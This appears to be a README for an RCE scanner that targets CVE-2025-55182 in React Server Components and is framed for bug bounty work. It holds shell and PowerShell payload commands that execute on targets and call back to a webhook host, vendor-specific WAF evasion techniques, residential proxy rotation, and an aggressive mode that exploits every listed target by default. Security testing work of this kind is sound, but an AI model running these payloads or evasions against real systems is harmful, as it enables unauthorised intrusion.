# React2Shell Scanner

**Version:** v2.27.1 | **Updated:** December 2025

Comprehensive scanner for CVE-2025-55182 (React Server Components RCE). Includes active RCE payload testing, OS fingerprinting, WAF bypass, callback verification, automatic NVD CVE correlation, and proxy IP tracking.

## Table of Contents

1. [Features](#features)
2. [Prerequisites](#prerequisites)
3. [Installation & Setup](#installation--setup)
4. [Quick Start](#quick-start)
5. [Running Scans](#running-scans)
6. [Understanding Scan Modes](#understanding-scan-modes)
7. [Advanced Features](#advanced-features)
8. [Results & Reporting](#results--reporting)
9. [Troubleshooting](#troubleshooting)
10. [Command Reference](#command-reference)
11. [References](#references)

---

## Features

- 🔥 **Aggressive RCE Payload Testing** - Multiple payload variants (Assetnote, lachlan2k POCs, PowerShell)
- 🎯 **OS Fingerprinting** - Auto-detects Windows/Linux, uses appropriate payloads
- 🛡️ **WAF Bypass** - 128KB junk data prepending to evade inspection
- ⚡ **Stop-on-RCE** - Scanning stops immediately when RCE confirmed
- 🔔 **Callback Verification** - Webhook support for definitive proof
- 📊 **NVD CVE Correlation** - Automatic search for related CVEs in National Vulnerability Database
- 📝 **Reproduction Steps** - Full instructions with manual verification process for bug bounty programs
- 🔍 **Subdomain Discovery** - Integrated subfinder and httpx for attack surface mapping
- 🌐 **Proxy IP Tracking** - Captures exit node IP used for each vulnerability detection
- 🤖 **AI-Enhanced Reports** - Optional Claude AI integration for professional bug bounty reports with impact analysis

---

## Prerequisites

Before starting, ensure you have:

- **Linux VPS** (Ubuntu/Debian recommended)
- **Proxy service** account ([Webshare.io](https://proxy.webshare.io/) recommended)
- **Optional:** NVD API key ([Request here](https://nvd.nist.gov/developers/request-an-api-key))
- **Optional:** Webhook.site URL for callback verification
- **Optional:** Anthropic API key for AI-enhanced reports ([Get here](https://console.anthropic.com/))

---

## Installation & Setup

Complete VPS setup guide - follow each step in order.

### Step 1: Connect to Your VPS

```bash
# SSH into your VPS (replace with your details)
ssh root@your-vps-ip
# Or if using a non-root user:
ssh username@your-vps-ip
```

### Step 2: Update System Packages

```bash
# Update package list
sudo apt update

# Upgrade existing packages (optional but recommended)
sudo apt upgrade -y
```

### Step 3: Install Python and Basic Tools

```bash
# Install Python 3.8+ and pip
sudo apt install python3 python3-pip python3-venv -y

# Verify Python installation
python3 --version
# Should show Python 3.8 or higher

# Install git (needed to clone repository)
sudo apt install git -y
```

### Step 4: Install Go Programming Language

```bash
# Remove any existing Go installation
sudo rm -rf /usr/local/go

# Download Go 1.24.11 (latest stable)
cd /tmp
wget https://go.dev/dl/go1.24.11.linux-amd64.tar.gz

# Extract Go to /usr/local
sudo tar -C /usr/local -xzf go1.24.11.linux-amd64.tar.gz

# Clean up downloaded file
rm go1.24.11.linux-amd64.tar.gz

# Add Go to PATH (permanent)
echo 'export PATH=$PATH:/usr/local/go/bin:~/go/bin' >> ~/.bashrc

# Reload shell configuration
source ~/.bashrc

# Verify Go installation
go version
# Should show: go version go1.24.11 linux/amd64
```

### Step 5: Install Go Tools (subfinder and httpx)

```bash
# Install subfinder (subdomain enumeration tool)
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest

# Install httpx (HTTP probing and tech detection)
go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest

# Verify tools are installed
subfinder -version
httpx -version
```

### Step 6: Install Additional Utilities

```bash
# Install jq (JSON processor - needed for parsing scan results)
sudo apt install jq -y

# Install screen (keeps scans running after SSH disconnect)
sudo apt install screen -y

# Verify installations
jq --version
screen -v
```

### Step 7: Clone React2Shell Repository

```bash
# Navigate to home directory (or wherever you want the project)
cd ~

# Clone the repository
git clone https://github.com/apskis/React2Shell.git

# Enter the project directory
cd React2Shell

# Verify you're in the right place
pwd
# Should show: /root/React2Shell (or /home/username/React2Shell)
```

### Step 8: Create Python Virtual Environment

```bash
# Create virtual environment (isolates Python dependencies)
python3 -m venv venv

# Activate virtual environment
source venv/bin/activate

# You should see (venv) in your prompt now
# Example: (venv) root@vps:~/React2Shell#
```

### Step 9: Install Python Dependencies

```bash
# Make sure virtual environment is activated (you should see (venv) in prompt)
# If not, run: source venv/bin/activate

# Upgrade pip to latest version
pip install --upgrade pip

# Install project dependencies
pip install -r requirements.txt

# Verify installation
pip list
# Should show: requests, urllib3
```

### Step 10: Make Scripts Executable

```bash
# Make shell scripts executable
chmod +x scripts/*.sh

# Verify scripts are executable
ls -la scripts/
# Should show 'x' (executable) permissions
```

### Step 11: Configure Screen (Recommended for Long Scans)

Screen keeps scans running after disconnecting from SSH. **Highly recommended** for production scans:

```bash
# Create screen configuration file
cat > ~/.screenrc << 'EOF'
# Enable scrollback buffer (useful for reviewing scan output)
defscrollback 10000

# Automatically detach on hangup (keeps session alive)
autodetach on

# Enable visual bell instead of beep
vbell off
EOF

# Verify configuration file was created
cat ~/.screenrc
```

**Screen Commands Reference:**
```bash
# Start new screen session with a name
screen -S scan-session

# List all screen sessions
screen -ls

# Reattach to a session
screen -r scan-session

# Reattach even if attached elsewhere (force)
screen -dr scan-session

# Detach from current session: Press Ctrl+A, then press D
# (Hold Ctrl, press A, release, then press D)
```

### Step 12: Configure API Credentials

#### Proxy (REQUIRED)

**Get Proxy Credentials:**

1. Sign up at [Webshare.io](https://proxy.webshare.io/) (or use existing account)
2. Go to Dashboard → Proxy List → Rotating Residential
3. Copy your username and password

**Set Proxy Environment Variable:**

```bash
# Replace YOUR_USERNAME and YOUR_PASSWORD with your actual credentials
export PROXY="http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80"

# Verify it's set
echo $PROXY
# Should show your proxy URL (credentials will be visible)
```

**Make Proxy Persistent (Survives Reboots):**

```bash
# Add to ~/.bashrc so it loads on every login
echo 'export PROXY="http://YOUR_USERNAME:YOUR_PASSWORD@p.webshare.io:80"' >> ~/.bashrc

# Reload configuration
source ~/.bashrc

# Verify it's still set
echo $PROXY
```

**Important Notes:**
- Don't use `sudo` when setting environment variables - it doesn't preserve them
- Replace `YOUR_USERNAME` and `YOUR_PASSWORD` with your actual Webshare.io credentials
- The proxy URL format must be exactly: `http://username:password@p.webshare.io:80`
- **Priority Order**: The `PROXY` environment variable has **highest priority** and will be used automatically if set, even if you also provide `--proxy` command-line arguments. This allows you to set a default proxy globally and override it only when needed.

#### NVD API Key (Optional)

The scanner automatically performs CVE correlation by searching the NVD (National Vulnerability Database) for related vulnerabilities based on detected technologies (React version, Next.js version, React Server Components).

Get free API key from [NVD](https://nvd.nist.gov/developers/request-an-api-key):

**Set environment variable:**
```bash
export NVD_API_KEY="your-api-key-here"
```

**Make it persistent (add to ~/.bashrc):**
```bash
echo 'export NVD_API_KEY="your-api-key-here"' >> ~/.bashrc
source ~/.bashrc
```

**How it works:**
- **With API key**: Scanner performs live NVD API queries for each vulnerable target, searching for CVEs related to detected React/Next.js versions and technologies. Results include CVSS scores, descriptions, and references. Higher rate limits (0.6s delay).
- **Without API key**: Uses local CVE database only (fallback mode). Lower rate limits (6s delay) if attempting API calls.

**What gets searched:**
- React version-specific CVEs (e.g., "React 19.0.0")
- Next.js version-specific CVEs (e.g., "Next.js 14.1.0")
- React Server Components vulnerabilities
- General React/Next.js security advisories

Results are saved in the enriched report file (`*_enriched.json`) with CVE details, severity ratings, and affected target counts.

#### Callback URL (Recommended for RCE Verification)

**Get Callback URL:**

1. Open https://webhook.site in your browser
2. Copy your unique URL (looks like: `https://webhook.site/unique-id-here`)
3. Keep the browser tab open to monitor callbacks

**Set Callback Environment Variable:**

```bash
# Replace YOUR-ID with the unique ID from webhook.site
export CALLBACK_URL="https://webhook.site/YOUR-ID"

# Verify it's set
echo $CALLBACK_URL
```

**Make Callback Persistent:**

```bash
# Add to ~/.bashrc
echo 'export CALLBACK_URL="https://webhook.site/YOUR-ID"' >> ~/.bashrc

# Reload configuration
source ~/.bashrc

# Verify it's still set
echo $CALLBACK_URL
```

**What to Look For:**
- When RCE is successful, your webhook receives: `GET /YOUR-ID?r=11111`
- The `r=11111` parameter proves the server executed the math calculation `$((41*271))`
- This provides definitive proof of code execution for bug bounty reports

#### Anthropic API Key (Optional - AI-Enhanced Reports)

The scanner can generate AI-enhanced bug bounty reports using Anthropic's Claude API. These reports include professional impact analysis, detailed reproduction steps, and context-aware remediation guidance.

**Get Anthropic API Key:**

1. Sign up at [Anthropic Console](https://console.anthropic.com/)
2. Go to API Keys → Create Key
3. Copy your API key (starts with `sk-ant-`)

**Set environment variable:**
```bash
export ANTHROPIC_API_KEY="sk-ant-api03-your-key-here"
```

**Make it persistent (add to ~/.bashrc):**
```bash
echo 'export ANTHROPIC_API_KEY="sk-ant-api03-your-key-here"' >> ~/.bashrc
source ~/.bashrc
```

**Install the AI dependency:**
```bash
# From the React2Shell directory with venv activated
pip install -e ".[ai]"
# Or just: pip install anthropic>=0.39.0
```

**How it works:**
- **With API key**: Reports are generated using Claude AI with professional bug bounty formatting, impact analysis, and step-by-step reproduction instructions
- **Without API key**: Uses static template reports (still comprehensive, just not AI-enhanced)

**Usage:**
```bash
# Generate AI-enhanced reports (after scanning)
python -m src.reporting.cli -i results.json -o reports/ --ai

# The scanner banner will show:
# [+] Anthropic API key: sk-an•••••••••••••••... (AI reports available)
```

---

## Quick Start - Your First Scan

Follow these steps to run your first scan:

### Step 1: Start Screen Session (Recommended)

```bash
# Start a named screen session (keeps scan running if you disconnect)
screen -S scan-session

# You'll see a new screen - you're now in the screen session
```

### Step 2: Navigate to Project Directory

```bash
# Go to React2Shell directory
cd ~/React2Shell

# Verify you're in the right place
pwd
```

### Step 3: Activate Virtual Environment

```bash
# Activate Python virtual environment
source venv/bin/activate

# You should see (venv) in your prompt
# Example: (venv) root@vps:~/React2Shell#
```

### Step 4: Verify Environment Variables

```bash
# Check that PROXY is set (REQUIRED)
echo $PROXY
# Should show: http://username:password@p.webshare.io:80

# Check CALLBACK_URL (optional but recommended)
echo $CALLBACK_URL
# Should show: https://webhook.site/YOUR-ID (if you set it)

# Check NVD_API_KEY (optional but recommended for CVE correlation)
echo $NVD_API_KEY
# Should show: your-api-key-here (if you set it)

# Check ANTHROPIC_API_KEY (optional for AI-enhanced reports)
echo $ANTHROPIC_API_KEY
# Should show: sk-ant-api03-your-key-here (if you set it)

# If PROXY is not set, go back to Step 12 and configure it
```

### Step 5: Create Target File

```bash
# Create a file with target domains (one per line)
echo "target.com" > domains.txt

# Or add multiple targets:
cat > domains.txt << EOF
target1.com
target2.com
target3.com
EOF

# Verify the file was created
cat domains.txt
```

### Step 6: Run Your First Scan

```bash
# Run the scan (replace 'my-scan' with your preferred name)
# This will create a folder: my-scan-scan/ with all results
./scripts/fast_scan.sh domains.txt my-scan

# The scan will:
# 1. Discover subdomains (subfinder)
# 2. Detect React/Next.js sites (httpx)
# 3. Scan for vulnerabilities (React2Shell scanner)
# 4. Correlate CVEs (NVD database)
# 5. Generate bug bounty reports
```

### Step 7: Monitor the Scan

```bash
# Watch the output - you'll see:
# - Subdomain discovery progress
# - React/Next.js detection results
# - Vulnerability scanning progress
# - RCE confirmations (if found)
# - CVE correlation results
# - Report generation status
```

### Step 8: Detach from Screen (Keep Scan Running)

```bash
# Press: Ctrl+A, then D (not Ctrl+D)
# Hold Ctrl, press A, release, then press D
# You'll see: [detached from screen-session]

# The scan continues running in the background!
```

### Step 9: Reattach to Screen (Check Progress)

```bash
# List all screen sessions
screen -ls

# Reattach to your scan session
screen -r scan-session

# You'll see the current scan output
```

### Step 10: Check Results

```bash
# After scan completes, check results folder
ls -la my-scan-scan/

# View vulnerable targets
cat my-scan-scan/my-scan_results.json | jq '.[] | select(.rce_confirmed == true)'

# View all results
cat my-scan-scan/my-scan_results.json | jq '.'

# Check reports
ls -la my-scan-scan/my-scan_reports/
```

**That's it!** Your first scan is complete. The scanner handles everything automatically.

**Next Steps:**
- Review results in the `my-scan-scan/` folder
- Check bug bounty reports in `my-scan-scan/my-scan_reports/`
- Re-scan with different options (see [Running Scans](#running-scans) section)

---

## Running Scans

### Complete Scan Workflow (Step-by-Step)

**Before Starting:**
- ✅ VPS is set up (Steps 1-12 completed)
- ✅ PROXY environment variable is set
- ✅ CALLBACK_URL is set (optional but recommended)
- ✅ You're in the React2Shell directory

**Step-by-Step Scan Process:**

#### 1. Start Screen Session

```bash
# Start a named screen session
screen -S scan-session

# You're now in a screen session (scan will continue if you disconnect)
```

#### 2. Navigate to Project

```bash
# Go to React2Shell directory
cd ~/React2Shell
```

#### 3. Activate Virtual Environment

```bash
# Activate Python virtual environment
source venv/bin/activate

# Verify: you should see (venv) in your prompt
```

#### 4. Verify Environment Variables

```bash
# Check PROXY (required)
echo $PROXY
# Must show: http://username:password@p.webshare.io:80

# Check CALLBACK_URL (optional)
echo $CALLBACK_URL
# Should show: https://webhook.site/YOUR-ID (if set)
```

#### 5. Prepare Target File

```bash
# Option A: Single target
echo "target.com" > domains.txt

# Option B: Multiple targets (create file with editor)
nano domains.txt
# Add one domain per line:
# target1.com
# target2.com
# target3.com
# Save: Ctrl+X, then Y, then Enter

# Option C: Multiple targets (one command)
cat > domains.txt << EOF
target1.com
target2.com
target3.com
EOF

# Verify file contents
cat domains.txt
```

#### 6. Run the Scan

```bash
# Basic scan command
./scripts/fast_scan.sh domains.txt program-name

# Example: Scan targets for "google-ai" program
./scripts/fast_scan.sh domains.txt google-ai

# This creates: google-ai-scan/ folder with all results
```

**What Happens During Scan:**

1. **Subdomain Discovery** (subfinder)
   - Discovers subdomains for each target domain
   - Saves to: `program-name_subs.txt`

2. **Tech Detection** (httpx)
   - Probes discovered subdomains
   - Detects React/Next.js sites
   - Saves to: `program-name_httpx.json`

3. **Vulnerability Scanning** (React2Shell scanner)
   - Scans React/Next.js endpoints
   - Tests for CVE-2025-55182
   - Executes RCE payloads (if enabled)
   - Saves to: `program-name_results.json`

4. **CVE Correlation** (NVD database)
   - Correlates findings with known CVEs
   - Enriches results with CVE details
   - Saves to: `program-name_cve_enriched.json`

5. **Report Generation**
   - Generates bug bounty reports
   - Saves to: `program-name_reports/` folder

#### 7. Monitor Scan Progress

```bash
# Watch the output in real-time
# You'll see:
# - [1/5] Subfinder → Subdomain enumeration
# - [2/5] httpx → Tech detection
# - [3/5] Scanner → Vulnerability detection
# - [4/5] CVE Correlate → CVE mapping
# - [5/5] Reports → Bug bounty report generation

# If RCE is confirmed, you'll see:
# ================================================================================
# [!!! RCE CONFIRMED !!!] https://target.com
# ================================================================================
```

#### 8. Detach from Screen (Keep Running)

```bash
# Press: Ctrl+A, then D
# (Hold Ctrl, press A, release, then press D)
# You'll see: [detached from scan-session]

# Scan continues running in background!
```

#### 9. Reattach to Check Progress

```bash
# List screen sessions
screen -ls

# Reattach to scan session
screen -r scan-session

# View current scan output
```

#### 10. Check Results After Completion

```bash
# Navigate to results folder
cd program-name-scan/

# List all result files
ls -la

# View vulnerable targets only
cat program-name_results.json | jq '.[] | select(.rce_confirmed == true)'

# View all results
cat program-name_results.json | jq '.'

# View CVE-enriched results
cat program-name_cve_enriched.json | jq '.cve_summary'

# Check bug bounty reports
ls -la program-name_reports/
cat program-name_reports/*.md
```

### Scan Options

**Default behavior (aggressive mode - all enabled by default):**
- ✅ **RCE payload testing**: ENABLED (sends actual RCE payloads to confirm vulnerability)
- ✅ **WAF bypass attempts**: ENABLED (prepends junk data to bypass WAFs)
- ✅ **Auth bypass testing**: ENABLED (tests authentication bypass on protected endpoints)
- ✅ **CVE correlation**: ENABLED (correlates findings with NVD database)
- ✅ **Uses `CALLBACK_URL` env var** if set (for RCE verification via webhook)
- ✅ **Uses `PROXY` env var** if set (for proxy rotation) - **highest priority** (overrides command-line `--proxy` if both are set)
- ✅ **Uses `NVD_API_KEY` env var** if set (for enhanced CVE lookups)

**All aggressive features are ON by default** - the scanner will actively test for RCE vulnerabilities. Use `--safe-mode` to disable all active testing.

**Safe mode** (indicator-only, no RCE execution):
```bash
./fast_scan.sh domains.txt program-name --safe-mode
```

**With explicit callback URL** (overrides env var if set):
```bash
./fast_scan.sh domains.txt program-name --callback "https://webhook.site/YOUR-ID"
```

**Disable specific features:**
```bash
# Disable RCE payload testing only (keep other aggressive features)
./fast_scan.sh domains.txt program-name --no-payload-test

# Disable WAF bypass only
./fast_scan.sh domains.txt program-name --no-waf-bypass

# Disable CVE correlation
./fast_scan.sh domains.txt program-name --no-correlate
```

**Re-scanning with cached results** (skip expensive discovery):

**Use `./fast_scan.sh --use-react` or `./fast_scan.sh --use-subs` for re-scans** - these options work with the shell scripts, not the direct scanner.

The scanner saves intermediate results from each scan stage. You can re-scan using these cached files to:
- **Save time**: Skip expensive subdomain enumeration and tech detection
- **Test different scan modes**: Re-run with different RCE payload options without re-discovering targets
- **Update results**: Re-scan after targets update their React versions or configurations
- **Debug issues**: Re-test specific targets after fixing scanner bugs or adding new payloads

**What gets cached:**
- `{program}_subs.txt` - Discovered subdomains from subfinder
- `{program}_httpx.json` - Tech detection results (React/Next.js sites)
- `{program}_react.txt` - Filtered React/Next.js endpoints ready for scanning

**Option 1: `--use-react` (Skip subfinder + httpx)**

This is the **fastest re-scan option**. It skips both subdomain enumeration and tech detection, using the cached React endpoints file directly.

**What it does:**
1. ✅ **Skips**: Subfinder subdomain enumeration (Step 1)
2. ✅ **Skips**: httpx tech detection (Step 2)
3. ✅ **Uses**: Cached React endpoints from `{program}_react.txt`
4. ✅ **Runs**: React2Shell scanner (Step 3)
5. ✅ **Runs**: CVE correlation (Step 4)
6. ✅ **Runs**: Report generation (Step 5)

**Time savings:** Typically saves 60-90% of scan time (subfinder + httpx can take hours for large programs)

**Usage:**
```bash
# Auto-detect cached file from scan folder (recommended)
./fast_scan.sh program-name --use-react -o program-name-scan

# Explicit file path
./fast_scan.sh program-name --use-react program-name-scan/program-name_react.txt -o program-name-scan
```

**When to use:**
- Re-testing with different RCE payload options (e.g., adding callback URL, trying WAF bypass)
- Re-scanning after updating scanner code or payloads
- Testing safe mode vs aggressive mode on same targets
- Quick verification after target updates (React version changes, patches)

**Output files:** Results are timestamped to preserve history:
- `{program}_re-scan_results_20251208_143022.json`
- `{program}_re-scan_cve_enriched_20251208_143022.json`
- `{program}_re-scan_reports_20251208_143022/`

**Option 2: `--use-subs` (Skip subfinder only)**

This option skips only subdomain enumeration but re-runs tech detection. Useful when you want to refresh the React endpoint list.

**What it does:**
1. ✅ **Skips**: Subfinder subdomain enumeration (Step 1)
2. ✅ **Uses**: Cached subdomains from `{program}_subs.txt`
3. ✅ **Runs**: httpx tech detection (Step 2) - **re-detects React/Next.js sites**
4. ✅ **Runs**: React2Shell scanner (Step 3)
5. ✅ **Runs**: CVE correlation (Step 4)
6. ✅ **Runs**: Report generation (Step 5)

**Time savings:** Saves subfinder time (typically 30-50% of total scan time)

**Usage:**
```bash
# Auto-detect cached file from scan folder
./fast_scan.sh program-name --use-subs -o program-name-scan

# Explicit file path
./fast_scan.sh program-name --use-subs program-name-scan/program-name_subs.txt -o program-name-scan
```

**When to use:**
- Targets may have updated their React/Next.js versions since last scan
- You want to refresh the React endpoint list (new deployments, new subdomains)
- Subfinder results are still valid but tech detection needs updating
- Testing different httpx tech detection options

**Output files:** Results are timestamped to preserve history (same as `--use-react`)

**Comparison:**

| Option | Subfinder | httpx Tech Detection | React Scanner | Use Case |
|--------|-----------|---------------------|---------------|----------|
| Full scan | ✅ Runs | ✅ Runs | ✅ Runs | Initial discovery |
| `--use-subs` | ⏭ Skipped | ✅ Runs | ✅ Runs | Refresh React endpoints |
| `--use-react` | ⏭ Skipped | ⏭ Skipped | ✅ Runs | Fastest re-scan |

**Example workflow:**

```bash
# Day 1: Initial full scan
./fast_scan.sh google_domains.txt google-ai
# Creates: google-ai-scan/ with all cached files

# Day 2: Re-scan with callback URL (fast - uses cached React endpoints)
export CALLBACK_URL="https://webhook.site/YOUR-ID"
./fast_scan.sh google-ai --use-react -o google-ai-scan
# Creates: google-ai-scan/google-ai_re-scan_results_TIMESTAMP.json

# Day 3: Re-scan in safe mode (no RCE payloads)
./fast_scan.sh google-ai --use-react -o google-ai-scan --safe-mode
# Creates: google-ai-scan/google-ai_re-scan_results_TIMESTAMP.json

# Day 4: Refresh React endpoints (targets may have updated)
./fast_scan.sh google-ai --use-subs -o google-ai-scan
# Re-runs httpx, creates new React endpoints list
```

**Important notes:**
- Cached files are auto-detected from the `-o` output folder if you don't specify a file path
- Re-scan results are timestamped to preserve history (original results are never overwritten)
- You can still use all other options (callback URL, safe mode, threads, etc.) with re-scanning
- Re-scanning still requires the `PROXY` environment variable (scanner still needs proxy for RCE testing)

**Single target testing:**
```bash
# Create single-target file
echo "https://target.com" > single.txt

# Run aggressive scan on specific targets
# Note: PROXY and CALLBACK_URL env vars are used automatically if set
python -m src.scan -f single.txt -o result.json
```

### Checking Results

```bash
# View all RCE confirmed targets
cat program-name-scan/program-name_results.json | jq '.[] | select(.rce_confirmed == true)'

# Get key details
cat program-name-scan/program-name_results.json | jq '.[] | select(.rce_confirmed == true) | {url, payload: .rce_test.payload_used, endpoint: .rce_test.successful_endpoint}'
```

**Important Notes:**
- If `CALLBACK_URL` is set as an environment variable (from Initial Setup), aggressive mode will **automatically use it** for RCE verification. No need to specify `--callback` unless you want to override it.
- If `PROXY` is set as an environment variable, it will be used **automatically with highest priority** (even over `--proxy` command-line arguments). This allows you to set a default proxy globally.
- Always use screen for long scans - detach (Ctrl+A, then D) so scans continue even if your SSH connection drops.

---

## Understanding Scan Modes

### Aggressive Mode (Default)

Sends RCE payloads to confirm vulnerability:

```bash
./fast_scan.sh domains.txt program-name
```

**Automatic Callback Usage:** If `CALLBACK_URL` is set as an environment variable (configured in Initial Setup), aggressive mode will **automatically use it** for RCE verification. You don't need to specify `--callback` unless you want to override the environment variable.

**What it does:**
1. OS fingerprints target (Windows/Linux)
2. Sends appropriate payloads (Unix shell / PowerShell)
3. Checks for RCE confirmation (X-Action-Redirect header, response body, callback if configured)
4. If RCE confirmed → stops scanning, reports immediately
5. If not confirmed → continues with indicator-based detection

**Output on RCE confirmation:**
```
================================================================================
[!!! RCE CONFIRMED !!!] https://target.com
================================================================================

  TARGET DETAILS:
  ---------------
  URL: https://target.com
  Payload: unix_shell
  Endpoint: /_next/rsc
  OS Detected: linux
  Verification Method: x-action-redirect

  REQUEST DETAILS:
  ----------------
  Method: POST
  Full URL: https://target.com/_next/rsc
  Content-Type: multipart/form-data; boundary=----WebKitFormBoundary...

  Headers Sent:
    Content-Type: multipart/form-data; boundary=...
    Next-Action: x
    Accept: */*

  CURL COMMAND (for reproduction):
  ---------------------------------
  curl -X POST 'https://target.com/_next/rsc' \
    -H 'Content-Type: multipart/form-data; boundary=...' \
    -H 'Next-Action: x' \
    --data-raw '...'

================================================================================
[SCANNING STOPPED] - Target confirmed vulnerable
================================================================================

[!] Full reproduction steps saved to results JSON
[!] See 'reproduction_steps' field for bug bounty report
```

### Safe Mode (Indicator-Only)

No code execution, just detects indicators:

```bash
./fast_scan.sh domains.txt program-name --safe-mode
```

**What it checks:**
- React/Next.js version detection
- RSC endpoint discovery
- Flight protocol markers
- Server Actions detection
- WAF protection
- Package.json exposure

---

## Advanced Features

### Payload Variants

The scanner tries multiple payload variants based on OS:

| Payload | OS | Command |
|---------|-----|---------|
| `unix_shell` | Linux | `sh -c "result=$((41*271)); curl -s <callback>?r=$result"` |
| `windows_powershell` | Windows | `powershell -c "$r=41*271; Invoke-WebRequest -Uri '<callback>?r=$r'"` |
| `lachlan_simple` | Both | Flight protocol exploitation via Function constructor |
| `webpack_gadget` | Both | Webpack-specific gadget chain |

**Verification:** All payloads calculate `41 * 271 = 11111`. This result appears in:
- `X-Action-Redirect` header
- Response body
- Callback URL parameter (`?r=11111`)

### Proxy IP Tracking (v2.25.0)

When a vulnerability is detected, the scanner automatically captures the proxy IP (exit node) that was used to initiate the payload request. This information is included in:

- **JSON Results**: `request_details.proxy_ip` field contains the exit node IP address
- **Console Output**: Displayed in the RCE confirmation banner under "REQUEST DETAILS"
- **Tracking**: Useful for correlating detections with specific proxy IPs for analysis

**Note:** The proxy IP is captured for your tracking purposes only. It is **not** included in the reproduction steps (which are designed for bug bounty programs to reproduce on their own infrastructure without proxy requirements).

**Example:**
```json
{
  "request_details": {
    "method": "POST",
    "url": "https://target.com/_next/rsc",
    "headers": {...},
    "proxy_ip": "203.0.113.42"
  }
}
```

### WAF Bypass

The scanner includes intelligent WAF bypass capabilities with both generic and **vendor-specific** techniques.

**Automatic WAF Detection:**
When scanning, the scanner automatically detects the WAF vendor via response headers and applies appropriate bypass techniques:

```
[WAF] Detected: Cloudflare
[WAF] Blocked (403), trying junk data bypass
[WAF] Trying Cloudflare-specific bypasses
[WAF] Bypass successful: cloudflare_unicode
```

**Supported WAF Vendors with Specific Bypasses:**

| WAF Vendor | Detection | Bypass Techniques |
|------------|-----------|-------------------|
| **Cloudflare** | cf-ray, cf-cache-status headers | Unicode encoding, trusted proxy headers, chunked transfer, case mixing |
| **AWS WAF** | x-amz-cf-id, CloudFront headers | Double URL encoding, JSON syntax exploitation, charset confusion |
| **Akamai** | x-akamai-transformed header | Browser spoofing, cookie manipulation, realistic headers |
| **Imperva/Incapsula** | x-iinfo, visitor-id headers | Mixed encoding (hex+URL), Unicode, header injection |
| **ModSecurity** | mod_security in Server header | SQL comment tricks, null byte injection, tab substitution |
| **F5 BIG-IP** | bigip, f5 in Server header | HTTP parameter pollution, path normalization, encoding |
| **FortiWeb** | fortiweb, fortinet in headers | Mixed encoding, header manipulation |
| **Barracuda** | barracuda in Server header | Case randomization, null byte prefix |
| **Sucuri** | x-sucuri-id header | Unicode, double encoding, header spoofing |
| **Google Cloud Armor** | x-cloud-trace-context header | Unicode encoding, internal IP spoofing |
| **Fastly** | x-fastly-request-id header | Unicode, header manipulation |
| **Citrix NetScaler** | ns-cache header | Unicode encoding, header spoofing |

**Bypass Flow:**
1. **Initial payload** → If blocked (403/406/429):
2. **Generic junk data bypass** (128KB random data prepended) → If still blocked:
3. **Vendor-specific bypasses** (up to 5 techniques based on detected WAF)

**Bypass Techniques Include:**
- **Encoding bypasses**: Unicode (%uXXXX), double URL encoding, mixed hex/URL
- **Header manipulation**: X-Forwarded-For, X-Real-IP, X-Originating-IP spoofing
- **Content-Type variations**: Changing content types to bypass inspection
- **Case manipulation**: Random case to evade pattern matching
- **Comment injection**: SQL-style comments (/**/) to break patterns
- **Browser spoofing**: Realistic User-Agent and browser headers

**Research Sources:**
- [Awesome-WAF](https://github.com/0xInfection/Awesome-WAF) - WAF detection and bypass techniques
- [Team82/Claroty Research](https://www.picussecurity.com/resource/blog/waf-bypass-using-json-based-sql-injection-attacks) - JSON-based WAF bypasses
- [Hacken WAF Bypass Cheat Sheet](https://hacken.io/discover/how-to-bypass-waf-hackenproof-cheat-sheet/)

### Callback Verification

For definitive RCE proof, use a callback URL. See [Step 4: Configure API Credentials](#step-4-configure-api-credentials) for setup instructions.

### CVE Correlation (Automatic)

The scanner automatically correlates scan findings with known CVEs from the NVD (National Vulnerability Database). This feature is **enabled by default** and runs after vulnerabilities are detected.

**How it works:**
1. After detecting vulnerabilities, the scanner analyzes detected technologies (React version, Next.js version, RSC endpoints)
2. Queries NVD API (if `NVD_API_KEY` is set) or uses local CVE database
3. Searches for related CVEs based on:
   - Detected React version (e.g., "React 19.0.0")
   - Detected Next.js version (e.g., "Next.js 14.1.0")
   - React Server Components indicators
   - General React/Next.js security advisories
4. Returns CVE details including:
   - CVE ID and description
   - CVSS severity scores
   - Published dates
   - Reference links

**Output:**
- Console output shows related CVEs found with severity ratings
- Enriched report file (`*_enriched.json`) contains full CVE details
- CVE summary with affected target counts

**Example output:**
```
CVE CORRELATION
============================================================
[+] Using NVD API key for enhanced lookups

Related CVEs Found: 3
  [CRITICAL] CVE-2025-55182 - 5 target(s)
       React Server Components RCE via malicious RSC payload...
  [HIGH] CVE-2024-34350 - 3 target(s)
       Next.js Server Actions redirect bypass...
```

**Note:** CVE correlation can be disabled with `--no-correlate` flag, but it's recommended to keep it enabled for comprehensive vulnerability assessment.

---

## Results & Reporting

### Output Files

All files in `{program}-scan/` folder:

| File | Description |
|------|-------------|
| `{program}_subs.txt` | Discovered subdomains |
| `{program}_httpx.json` | Tech detection results |
| `{program}_react.txt` | Filtered React/Next.js URLs |
| `{program}_results.json` | **Main results with RCE confirmation** |
| `{program}_cve_enriched.json` | **CVE-enriched results with NVD search data** (includes related CVEs, CVSS scores, references) |
| `{program}_reports/` | Bug bounty reports |

### Results JSON Structure

```json
{
  "url": "https://target.com",
  "rce_confirmed": true,
  "confidence": "critical",
  "confidence_score": 100,
  "rce_test": {
    "rce_confirmed": true,
    "payload_used": "unix_shell",
    "successful_endpoint": "/_next/rsc",
    "os_detected": {"os": "linux", "confidence": "high"}
  },
  "request_details": {
    "method": "POST",
    "url": "https://target.com/_next/rsc",
    "headers": {...},
    "body": "...",
    "response_status": 200,
    "response_headers": {...},
    "proxy_ip": "203.0.113.42"
  },
  "curl_command": "curl -X POST ...",
  "reproduction_steps": "... (full analyst guide) ..."
}
```

### Bug Bounty Reporting

#### AI-Enhanced Reports (Recommended)

If you have an Anthropic API key configured, generate professional AI-enhanced reports:

```bash
# Generate AI-enhanced reports
python -m src.reporting.cli -i results.json -o reports/ --ai

# Or with explicit API key
python -m src.reporting.cli -i results.json -o reports/ --ai --api-key "sk-ant-..."
```

**AI-enhanced reports include:**
- **Executive Summary** - Non-technical overview for stakeholders
- **Impact Analysis** - Business risk assessment with CVSS scoring
- **Detailed Reproduction Steps** - Step-by-step manual verification process
- **Technical Evidence** - Request/response details, curl commands
- **Remediation Guidance** - Context-aware fix recommendations
- **Professional Formatting** - Bug bounty platform-ready format

**Static reports (default, no API key needed):**
```bash
python -m src.reporting.cli -i results.json -o reports/
```

#### For RCE Confirmed Findings

